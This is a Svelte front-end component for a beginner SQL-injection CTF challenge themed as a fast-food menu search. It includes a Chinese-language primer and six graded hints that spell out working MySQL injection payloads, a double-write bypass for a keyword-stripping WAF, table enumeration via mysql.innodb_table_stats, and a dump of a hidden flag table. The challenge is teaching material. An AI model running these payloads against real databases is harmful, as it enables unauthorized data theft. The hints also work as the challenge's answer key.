<script lang="ts">
interface MenuRow {
	col1: string | number;
	col2: string | number;
	col3: string | number;
	col4: string | number;
}

interface DebugInfo {
	rawInput: string;
	wafRemoved: string[];
	afterWaf: string;
	sql: string | null;
}

interface QueryResponse {
	ok: boolean;
	wafBlocked?: boolean;
	sqlError?: boolean;
	error?: string;
	hint?: string;
	totalRows?: number;
	row?: MenuRow | null;
	note?: string | null;
	debug?: DebugInfo;
}

let query = "";
let loading = false;
let result: QueryResponse | null = null;
let showDebug = true;
let showPrimer = false;
let apiOfflineNote = false;
let searchBoxEl: HTMLDivElement | undefined;

let revealedHints = 0;

// 新手实时解题里程碑（纯前端进度反馈）
let stepTriggeredError = false;
let stepBypassedWaf = false;
let stepFoundTable = false;
let stepGotFlag = false;

let flagInput = "";
let verifying = false;
let verifyResult: { correct: boolean; message: string } | null = null;

const HINTS = [
	{
		title: "Hint 1 · 第一步：打破原本的查询语句",
		content:
			"后台把你的输入直接塞进了单引号里：LIKE '%【你的输入】%'。试着只输入一个单引号 '，看看数据库是不是会因为“多出来一个引号”而报错！",
		tryPayload: "'",
	},
	{
		title: "Hint 2 · 第二步：用 # 注释掉尾巴，并清空前半句",
		content:
			"在 SQL 里，# 后面的内容会被当成注释直接忽略。先试 zzz' # —— 因为菜单里没有叫 zzz 的菜，前半句会查出 0 条结果，正好把第 1 行展示位空出来给后面用！",
		tryPayload: "zzz' #",
	},
	{
		title: "Hint 3 · 第三步：尝试 UNION 拼接，观察 WAF 怎么拦你",
		content:
			"UNION SELECT 可以把“另一段查询的结果”拼到后面一起显示。试着发送 zzz' union select 1,2,3,4 #，然后看下面黑色的「SQL 调试面板」：你会发现 union 和 select 被 WAF 删掉了！",
		tryPayload: "zzz' union select 1,2,3,4 #",
	},
	{
		title: "Hint 4 · 第四步：双写绕过单趟删除 WAF，测出列数",
		content:
			"这个 WAF 只会“从左到右删一遍”关键词。如果你把 union 写成 ununionion，它删掉中间的 union 后，左右两截 un + ion 会重新拼回 union！同理 select 写成 sselectelect，试试看吧~",
		tryPayload: "zzz' ununionion sselectelect 1,2,3,4 #",
	},
	{
		title: "Hint 5 · 第五步：查出数据库里藏着哪张神秘表",
		content:
			"你已经看到第 2 列会显示在菜品名位置！现在我们想知道数据库里还有什么表。注意 from 也会被 WAF 删掉，所以要双写成 frfromom。MySQL 8 里可以从 mysql.innodb_table_stats 查表名：",
		tryPayload:
			"zzz' ununionion sselectelect 1,table_name,3,4 frfromom mysql.innodb_table_stats #",
	},
	{
		title: "Hint 6 · 最后一步：从隐藏表取出 Flag！",
		content:
			"查到隐藏表叫 vme50_secret 了！而且它正好也是 4 列，直接用 * 读取全部列就能把 Flag 显示在第 2 列（菜品名）位置：",
		tryPayload: "zzz' ununionion sselectelect * frfromom vme50_secret #",
	},
];

async function runQuery(customQuery?: string, scrollToBox = false) {
	if (customQuery !== undefined) {
		query = customQuery;
	}
	if (scrollToBox) {
		searchBoxEl?.scrollIntoView({ behavior: "smooth", block: "start" });
	}
	loading = true;
	apiOfflineNote = false;
	try {
		const resp = await fetch(
			`/api/ctf/crazy-thursday?q=${encodeURIComponent(query)}`,
		);
		const contentType = resp.headers.get("content-type") ?? "";
		if (!contentType.includes("application/json")) {
			apiOfflineNote = true;
			result = null;
			return;
		}
		const data = (await resp.json()) as QueryResponse;
		result = data;

		// 更新新手里程碑
		if (data.sqlError) stepTriggeredError = true;
		if (
			data.ok &&
			data.debug &&
			data.debug.wafRemoved.length > 0 &&
			/union\s+select/i.test(data.debug.afterWaf)
		) {
			stepBypassedWaf = true;
		}
		const col2Text = String(data.row?.col2 ?? "");
		if (col2Text.includes("vme50_secret")) stepFoundTable = true;
		if (col2Text.includes("flag{")) {
			stepFoundTable = true;
			stepGotFlag = true;
		}
	} catch {
		apiOfflineNote = true;
		result = null;
	} finally {
		loading = false;
	}
}

async function verifyFlag() {
	if (!flagInput.trim()) return;
	verifying = true;
	try {
		const resp = await fetch("/api/ctf/crazy-thursday/verify", {
			method: "POST",
			headers: { "content-type": "application/json" },
			body: JSON.stringify({ flag: flagInput.trim() }),
		});
		const data = (await resp.json()) as {
			ok: boolean;
			correct?: boolean;
			message?: string;
		};
		verifyResult = {
			correct: Boolean(data.correct),
			message: data.message ?? "校验失败",
		};
		if (data.correct) {
			stepGotFlag = true;
		}
	} catch {
		verifyResult = {
			correct: false,
			message: "无法连接到后端校验接口（本地请运行 pnpm dev:worker）",
		};
	} finally {
		verifying = false;
	}
}
</script>

<div class="space-y-5">
	<!-- Beginner 30-Second Primer (Collapsible) -->
	<div class="rounded-2xl border border-sky-500/25 bg-sky-500/[0.07] overflow-hidden">
		<button
			type="button"
			on:click={() => (showPrimer = !showPrimer)}
			class="w-full px-5 py-3.5 text-left flex items-center justify-between gap-2 hover:bg-sky-500/10 transition"
		>
			<div class="flex items-center gap-2">
				<span class="text-base">📘</span>
				<span class="font-bold text-sm text-sky-800 dark:text-sky-200">
					没接触过网安？点这里 30 秒看懂本题前置知识
				</span>
			</div>
			<span class="text-xs font-medium text-sky-700 dark:text-sky-300 shrink-0">
				{showPrimer ? "收起 ▲" : "展开阅读 ▼"}
			</span>
		</button>

		{#if showPrimer}
			<div class="px-5 pb-4 pt-1 grid grid-cols-1 md:grid-cols-2 gap-3 text-xs leading-relaxed text-black/75 dark:text-white/80">
				<div class="rounded-xl p-3 bg-white/65 dark:bg-slate-900/50 border border-black/5 dark:border-white/10 space-y-1">
					<div class="font-bold text-black/90 dark:text-white/95">1. 什么是 SQL 注入？</div>
					<p>
						你输入 <code>鸡翅</code> 时，后台其实拼出了一句查表指令：
						<code class="block mt-1 px-2 py-1 rounded bg-black/5 dark:bg-white/10 break-all">
							SELECT id, name, price, stock FROM menu WHERE name LIKE '%鸡翅%'
						</code>
						如果你故意输入单引号 <code>'</code>，就能提前结束引号，把后面自己写的指令当成数据库命令执行！
					</p>
				</div>

				<div class="rounded-xl p-3 bg-white/65 dark:bg-slate-900/50 border border-black/5 dark:border-white/10 space-y-1">
					<div class="font-bold text-black/90 dark:text-white/95">2. 注释符 <code>#</code> 的作用</div>
					<p>
						提前加了单引号后，原本句子尾巴上多余的 <code>%'</code> 会导致语法报错。在 MySQL 里加上 <code>#</code>，就能把后面的尾巴全部注释掉（让数据库无视它）。
					</p>
				</div>

				<div class="rounded-xl p-3 bg-white/65 dark:bg-slate-900/50 border border-black/5 dark:border-white/10 space-y-1">
					<div class="font-bold text-black/90 dark:text-white/95">3. <code>UNION SELECT</code> 联合查询</div>
					<p>
						<code>UNION</code> 就像把两张查询结果表上下粘在一起，要求上下两张表的<strong>列数必须相同</strong>（比如都是 4 列）。这样就能借菜单页面顺便把别的表里的秘密印出来。
					</p>
				</div>

				<div class="rounded-xl p-3 bg-white/65 dark:bg-slate-900/50 border border-black/5 dark:border-white/10 space-y-1">
					<div class="font-bold text-black/90 dark:text-white/95">4. 什么是“双写绕过 WAF”？</div>
					<p>
						WAF 是拦截攻击的保安。如果保安偷懒<strong>只删一遍</strong> <code>select</code>，那我们写 <code>s<u>select</u>elect</code>，保安剪掉中间那段后，剩下的 <code>s</code> + <code>elect</code> 刚好又拼回了 <code>select</code>！
					</p>
				</div>
			</div>
		{/if}
	</div>

	<!-- Progress Milestones -->
	<div class="grid grid-cols-2 sm:grid-cols-4 gap-2 text-xs">
		<div class="rounded-xl px-3 py-2 border flex items-center gap-2 transition {stepTriggeredError ? 'bg-emerald-500/15 border-emerald-500/35 text-emerald-700 dark:text-emerald-300 font-semibold' : 'bg-black/[0.03] dark:bg-white/[0.04] border-black/10 dark:border-white/10 text-black/50 dark:text-white/50'}">
			<span>{stepTriggeredError ? "✅" : "1️⃣"}</span>
			<span>触发 SQL 报错</span>
		</div>
		<div class="rounded-xl px-3 py-2 border flex items-center gap-2 transition {stepBypassedWaf ? 'bg-emerald-500/15 border-emerald-500/35 text-emerald-700 dark:text-emerald-300 font-semibold' : 'bg-black/[0.03] dark:bg-white/[0.04] border-black/10 dark:border-white/10 text-black/50 dark:text-white/50'}">
			<span>{stepBypassedWaf ? "✅" : "2️⃣"}</span>
			<span>双写绕过 WAF</span>
		</div>
		<div class="rounded-xl px-3 py-2 border flex items-center gap-2 transition {stepFoundTable ? 'bg-emerald-500/15 border-emerald-500/35 text-emerald-700 dark:text-emerald-300 font-semibold' : 'bg-black/[0.03] dark:bg-white/[0.04] border-black/10 dark:border-white/10 text-black/50 dark:text-white/50'}">
			<span>{stepFoundTable ? "✅" : "3️⃣"}</span>
			<span>发现隐藏表</span>
		</div>
		<div class="rounded-xl px-3 py-2 border flex items-center gap-2 transition {stepGotFlag ? 'bg-emerald-500/15 border-emerald-500/35 text-emerald-700 dark:text-emerald-300 font-semibold' : 'bg-black/[0.03] dark:bg-white/[0.04] border-black/10 dark:border-white/10 text-black/50 dark:text-white/50'}">
			<span>{stepGotFlag ? "✅" : "4️⃣"}</span>
			<span>查出 Flag</span>
		</div>
	</div>

	<!-- Search Box -->
	<div
		bind:this={searchBoxEl}
		class="scroll-mt-24 rounded-2xl p-5 bg-white/55 dark:bg-white/[0.04] border border-black/10 dark:border-white/10 space-y-4"
	>
		<div class="flex flex-wrap items-center justify-between gap-2">
			<div class="font-bold text-base text-black/90 dark:text-white/95">
				🍗 疯狂星期四菜单查询
			</div>
			<div class="flex flex-wrap items-center gap-1.5 text-xs">
				<span class="text-black/45 dark:text-white/45">快捷示例：</span>
				<button
					type="button"
					on:click={() => runQuery("鸡翅")}
					class="px-2 py-0.5 rounded-md bg-black/5 dark:bg-white/10 hover:text-[var(--primary)] transition"
				>
					鸡翅
				</button>
				<button
					type="button"
					on:click={() => runQuery("全家桶")}
					class="px-2 py-0.5 rounded-md bg-black/5 dark:bg-white/10 hover:text-[var(--primary)] transition"
				>
					全家桶
				</button>
				<button
					type="button"
					on:click={() => runQuery("'")}
					class="px-2 py-0.5 rounded-md bg-amber-500/15 text-amber-700 dark:text-amber-300 hover:bg-amber-500/25 font-mono transition"
				>
					测试 '
				</button>
			</div>
		</div>

		<form
			on:submit|preventDefault={() => runQuery()}
			class="flex flex-col sm:flex-row gap-2.5"
		>
			<input
				type="text"
				bind:value={query}
				placeholder="输入菜品关键词，例如：鸡翅、蛋挞，或尝试你的 SQL Payload..."
				class="flex-1 rounded-xl px-4 py-2.5 text-sm font-mono bg-white/80 dark:bg-slate-900/70 border border-black/15 dark:border-white/15 text-black/90 dark:text-white/90 focus:outline-none focus:border-[var(--primary)]"
			/>
			<button
				type="submit"
				disabled={loading}
				class="px-6 py-2.5 rounded-xl bg-[var(--primary)] text-white font-semibold text-sm hover:brightness-110 active:scale-95 disabled:opacity-50 transition shrink-0"
			>
				{loading ? "查询中..." : "查询菜品"}
			</button>
		</form>

		{#if apiOfflineNote}
			<div class="rounded-xl p-4 bg-amber-500/15 border border-amber-500/30 text-sm text-amber-800 dark:text-amber-200">
				未能连接到 Cloudflare Worker 后端接口 <code>/api/ctf/crazy-thursday</code>。
				若你在本地预览，请先运行 <code>pnpm build</code> 再运行 <code>pnpm dev:worker</code> 联调后端；线上部署到 Cloudflare 后会自动可用。
			</div>
		{/if}

		<!-- Query Result Card -->
		{#if result}
			{#if result.ok}
				<div class="rounded-xl p-4 bg-emerald-500/10 border border-emerald-500/25 space-y-2">
					{#if result.row}
						<div class="flex flex-wrap items-center justify-between gap-2">
							<div class="text-lg font-bold text-black/90 dark:text-white/95 font-mono break-all select-all">
								{result.row.col2}
							</div>
							<div class="flex items-center gap-3 text-sm font-mono">
								<span class="px-2.5 py-0.5 rounded-md bg-rose-500/15 text-rose-600 dark:text-rose-300 font-semibold">
									{result.row.col3} 元
								</span>
								<span class="px-2.5 py-0.5 rounded-md bg-sky-500/15 text-sky-700 dark:text-sky-300">
									剩余 {result.row.col4} 份
								</span>
							</div>
						</div>
					{:else}
						<div class="text-sm text-black/65 dark:text-white/65">
							没有查询到任何记录（0 rows）。
						</div>
					{/if}
					{#if result.note}
						<div class="text-xs text-black/60 dark:text-white/65 pt-1 border-t border-black/10 dark:border-white/10">
							{result.note}
						</div>
					{/if}
				</div>
			{:else}
				<div class="rounded-xl p-4 bg-rose-500/10 border border-rose-500/30 space-y-2">
					<div class="text-xs font-bold uppercase tracking-wider text-rose-600 dark:text-rose-300">
						{result.wafBlocked ? "WAF 拦截" : "数据库异常报错"}
					</div>
					<pre class="text-xs font-mono text-rose-700 dark:text-rose-200 whitespace-pre-wrap break-all">{result.error}</pre>
					{#if result.hint}
						<div class="text-xs text-amber-700 dark:text-amber-300 pt-1.5 border-t border-rose-500/20">
							💡 {result.hint}
						</div>
					{/if}
				</div>
			{/if}

			<!-- Educational SQL / WAF Visualizer -->
			{#if result.debug}
				<div class="rounded-xl border border-black/10 dark:border-white/10 overflow-hidden">
					<button
						type="button"
						on:click={() => (showDebug = !showDebug)}
						class="w-full px-4 py-2.5 text-left text-xs font-semibold flex items-center justify-between bg-black/[0.04] dark:bg-white/[0.05] text-black/75 dark:text-white/80 hover:bg-black/[0.07] dark:hover:bg-white/[0.08] transition"
					>
						<span>🔍 教学调试面板：查看 WAF 过滤与拼接后的 SQL</span>
						<span>{showDebug ? "收起 ▲" : "展开 ▼"}</span>
					</button>
					{#if showDebug}
						<div class="p-4 space-y-2 text-xs font-mono bg-slate-950/90 text-slate-200">
							<div>
								<span class="text-slate-400">原始输入：</span>
								<span class="text-sky-300 break-all">{result.debug.rawInput || "(空)"}</span>
							</div>
							<div>
								<span class="text-slate-400">WAF 删词：</span>
								{#if result.debug.wafRemoved.length > 0}
									<span class="text-rose-400">{result.debug.wafRemoved.join(", ")}</span>
								{:else}
									<span class="text-emerald-400">无触发</span>
								{/if}
							</div>
							<div>
								<span class="text-slate-400">过滤结果：</span>
								<span class="text-amber-300 break-all">{result.debug.afterWaf || "(空)"}</span>
							</div>
							{#if result.debug.sql}
								<div class="pt-1.5 border-t border-white/10">
									<span class="text-slate-400">最终 SQL：</span>
									<span class="text-emerald-300 break-all">{result.debug.sql}</span>
								</div>
							{/if}
						</div>
					{/if}
				</div>
			{/if}
		{/if}
	</div>

	<!-- Smooth 6-Step Progressive Hints -->
	<div class="rounded-2xl p-5 bg-white/55 dark:bg-white/[0.04] border border-black/10 dark:border-white/10 space-y-3">
		<div class="flex flex-wrap items-center justify-between gap-2">
			<div class="font-bold text-sm text-black/85 dark:text-white/90">
				💡 阶梯式引导提示（共 6 步，按需逐级解锁）
			</div>
			<div class="flex gap-2">
				{#if revealedHints < HINTS.length}
					<button
						type="button"
						on:click={() => (revealedHints += 1)}
						class="px-3 py-1 rounded-lg text-xs font-semibold bg-[var(--btn-regular-bg)] text-[var(--primary)] hover:brightness-95 transition"
					>
						解锁下一条 ({revealedHints}/{HINTS.length})
					</button>
				{/if}
				{#if revealedHints > 0}
					<button
						type="button"
						on:click={() => (revealedHints = 0)}
						class="px-2.5 py-1 rounded-lg text-xs text-black/50 dark:text-white/50 hover:bg-black/5 dark:hover:bg-white/10 transition"
					>
						收起全部
					</button>
				{/if}
			</div>
		</div>

		{#if revealedHints === 0}
			<p class="text-xs text-black/50 dark:text-white/50">
				完全不知道从哪下手？先展开最上面的「30 秒前置知识」，或者点右上角逐级解锁引导提示（每步都支持一键填入体验）。
			</p>
		{:else}
			<div class="space-y-2.5">
				{#each HINTS.slice(0, revealedHints) as h}
					<div class="rounded-xl p-3.5 bg-sky-500/10 border border-sky-500/20 text-xs space-y-2 leading-relaxed">
						<div class="flex flex-wrap items-center justify-between gap-2">
							<div class="font-bold text-sky-700 dark:text-sky-300">{h.title}</div>
							<button
								type="button"
								on:click={() => runQuery(h.tryPayload, true)}
								class="px-2.5 py-0.5 rounded-md text-[11px] font-semibold bg-sky-500/20 text-sky-700 dark:text-sky-200 hover:bg-sky-500/30 transition"
							>
								填入并运行体验 →
							</button>
						</div>
						<div class="text-black/75 dark:text-white/80">{h.content}</div>
						<div class="px-2.5 py-1.5 rounded-lg bg-black/5 dark:bg-slate-950/60 font-mono text-[11px] text-black/80 dark:text-emerald-300 break-all select-all">
							{h.tryPayload}
						</div>
					</div>
				{/each}
			</div>
		{/if}
	</div>

	<!-- Flag Submission -->
	<div class="rounded-2xl p-5 bg-white/55 dark:bg-white/[0.04] border border-black/10 dark:border-white/10 space-y-3">
		<div class="font-bold text-sm text-black/85 dark:text-white/90">
			🚩 提交 Flag 验证通关
		</div>
		<form
			on:submit|preventDefault={verifyFlag}
			class="flex flex-col sm:flex-row gap-2.5"
		>
			<input
				type="text"
				bind:value={flagInput}
				placeholder={"输入查到的 flag{...}"}
				class="flex-1 rounded-xl px-4 py-2 text-sm font-mono bg-white/80 dark:bg-slate-900/70 border border-black/15 dark:border-white/15 text-black/90 dark:text-white/90 focus:outline-none focus:border-[var(--primary)]"
			/>
			<button
				type="submit"
				disabled={verifying || !flagInput.trim()}
				class="px-5 py-2 rounded-xl bg-emerald-600 text-white font-semibold text-sm hover:bg-emerald-500 disabled:opacity-50 transition shrink-0"
			>
				{verifying ? "校验中..." : "提交验证"}
			</button>
		</form>
		{#if verifyResult}
			<div
				class="rounded-xl px-4 py-2.5 text-sm font-medium border {verifyResult.correct
					? 'bg-emerald-500/15 border-emerald-500/35 text-emerald-700 dark:text-emerald-300'
					: 'bg-rose-500/10 border-rose-500/30 text-rose-700 dark:text-rose-300'}"
			>
				{verifyResult.correct ? "🎉 " : "❌ "}{verifyResult.message}
			</div>
		{/if}
	</div>
</div>
